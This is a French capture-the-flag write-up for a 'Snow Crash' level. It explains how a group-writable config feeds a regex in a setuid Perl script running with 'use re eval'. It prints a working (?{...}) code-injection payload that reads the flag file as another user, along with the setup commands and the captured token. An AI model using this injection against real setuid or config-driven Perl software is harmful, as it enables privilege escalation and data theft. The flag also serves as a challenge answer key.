**Snow Crash — level06**

Arrivé sur le niveau 6

Le README / id / groups :
```sh
level06@snowcrash:~$ id
uid=1007(level06) gid=1009(level06) groups=1009(level06),1001(levelgroup),4006(raven)
level06@snowcrash:~$ cat README 
Nothing passes through the Raven unread.
```
J'appartiens au groupe `raven` (gid 4006). C'est le pivot.

## Repérage — rupture avec les niveaux précédents

Pas de timer systemd cette fois ; j'énumère par groupe :
```sh
level06@snowcrash:~$ find / -group raven 2>/dev/null
/etc/raven
/etc/raven/raven.conf
/opt/snowcrash/level06/raven
/opt/snowcrash/level06/raven.pl
```

Les droits, lus comme une matrice input/output :
```sh
-r-sr-x---  1 flag06 raven 16224  raven        # setuid flag06, x par le groupe → je l'EXÉCUTE → tourne en flag06. Pas de w.
-r--r-----  1 flag06 raven 10486  raven.pl     # r par le groupe → je LIS la logique. Pas de w (≠ level04/05).
-rw-rw-r--  1 root   raven    154  raven.conf   # rw par le groupe → j'ÉCRIS. Le seul fichier que je contrôle.
```

Différence clé avec les niveaux précédents : le vecteur d'exécution privilégiée n'est plus une tâche planifiée, c'est un **binaire setuid que je lance moi-même**. Conséquence directe : sa sortie me revient en terminal — ça simplifiera l'exfil.

Pourquoi un binaire compilé **et** un `.pl` ? Parce que le noyau Linux ignore le bit setuid sur un script interprété. Le binaire `raven` est un wrapper setuid qui lance `raven.pl` en flag06.

## Le tell : `use re 'eval'`

`raven.pl` se présente comme un analyseur de logs. Ligne 14 :
```perl
use re 'eval';
```
Aucune justification fonctionnelle. Son seul rôle : lever l'interdiction Perl d'exécuter un bloc de code embarqué `(?{ ... })` quand la regex provient d'une **variable interpolée**. Sans le pragma → `Eval-group not allowed at runtime`. Avec → exécution.

Le mécanisme en trois briques :
1. En Perl, `/$x/` interpole le *contenu* de `$x` dans la source de la regex. Qui contrôle `$x` contrôle le code source de la regex, pas juste une valeur à chercher.
2. `(?{ ... })` dans une regex n'est pas du matching : c'est du Perl exécuté quand le moteur passe sur ce nœud.
3. `use re 'eval'` autorise (2) à venir de (1).

D'où le README : *« Nothing passes through the Raven unread »* — *read* au sens de l'interpréteur qui évalue, pas de la lecture d'un fichier.

## Le sink exact

La conf est parsée en INI `clé = valeur`, et seule une clé **déjà présente** dans `%CONFIG` peut être écrasée (l. 102 `… if exists $CONFIG{$key}`). Parmi les défauts, celles qui *ressemblent* à des patterns :

| clé | consommée par | regex ? | atteinte ? |
|---|---|---|---|
| `loglevel_pattern` | l.281 `$line =~ /$pattern/` | ✓ | ✓ |
| `hostname_pattern` | l.140 `=~` dans `validate_hostname_field` | ✓ | ✗ code mort |
| `pid_pattern` | l.134 `=~` dans `validate_pid_field` | ✓ | ✗ code mort |
| `timestamp_format` | l.78 `strftime(...)` | ✗ gabarit de date | — |

`timestamp_format` ressemble à un pattern mais part dans `strftime()` (formatage de date, zéro regex). `validate_hostname_field` / `validate_pid_field` ne sont appelées **nulle part** dans le flux de `main()`. Reste **une seule** regex à la fois contrôlable (filtre `exists`) et réellement atteinte : `loglevel_pattern`, en l. 281.

## La chaîne

```
j'écris raven.conf  →  log_dir + loglevel_pattern   (passent le filtre `exists`)
      │
raven (setuid flag06)  →  raven.pl s'exécute en flag06
      │
load_config()   écrase log_dir + loglevel_pattern
      │
collect_log_files(log_dir)  →  mon fichier est retenu
      │
process_log_file() → while(<ligne>) → /$loglevel_pattern/   ← (?{...}) exécuté, en flag06
```

## Atteindre le match — le détour par `log_dir`

Le `(?{...})` ne tire que si la l. 281 est atteinte : il faut qu'un fichier soit collecté **et** qu'il contienne au moins une ligne. Je dévie `log_dir` vers un dossier à moi pour tout maîtriser :

```sh
mkdir /tmp/log
echo "Hello" > /tmp/log/test     # ≥ 1 ligne, sinon la boucle while ne tourne pas
chmod -R 777 /tmp/log              # flag06 doit traverser le dossier (o+x) et lire le fichier (o+r)
```

Pièges rencontrés en route :
- Fichier **vide** (`touch`) → collecté (taille 0 passe `min_size=0`) mais 0 ligne → `Total lines : 0`, le bloc ne tire jamais.
- Permissions : le binaire tourne en **flag06**, hors de mon groupe → ce sont les bits *others* qui décident. Dossier `o+rx`, fichier `o+r`. Sinon `-f`/`open` échouent en silence (l'`audit` d'erreur n'écrit rien, `enable_report=0`).
- Parseur l. 100 `$val =~ s/#.*$//` → aucun `#` dans la charge, sous peine de troncature.

## La charge

Conf finale :
```ini
log_dir          = /tmp/log
max_size         = 10485760
retention_days   = 7
loglevel_pattern = (?{ my $path='/home/flag06/.flag'; open(my $fh,'<',$path); my $content = do { local $/; <$fh> }; print $content; close($fh) })
```
Le bloc, exécuté en flag06, slurp `/home/flag06/.flag` et l'imprime. Pas de délimiteur après `(?{...})` → le pattern matche vide en position 0 → une seule exécution par ligne.

## Exfiltration

Contraste net avec 04/05 : là-bas l'exécution venait d'un timer (invisible → détours par stderr/log ou fichier `/tmp` monde-lisible). Ici je lance `raven` moi-même → stdout me revient direct. Le bloc n'a qu'à `print`.

```sh
level06@snowcrash:/opt/snowcrash/level06$ ./raven 
wizelohxamaiuiia2uinaes4a
Raven log analyser v2.4.1
  Total lines   : 1
  Matched       : 1
  Skipped files : 0
  Errors        : 0
```
Le flag sort **avant** le résumé : le `print` du bloc s'exécute dans `process_log_file` (l. 281), alors que `print_summary` ne vient qu'après la boucle. `Matched : 1` confirme au passage que la regex a « matché » (le bloc matche vide, ça compte comme un match).

La faille : un binaire setuid (flag06) passe à un moteur de regex Perl — avec `use re 'eval'` actif — une valeur que level06 contrôle via une conf group-writable. Le bloc `(?{...})` glissé dans `loglevel_pattern` s'exécute alors en flag06.

token level06 :
```sh
wizelohxamaiuiia2uinaes4a
```
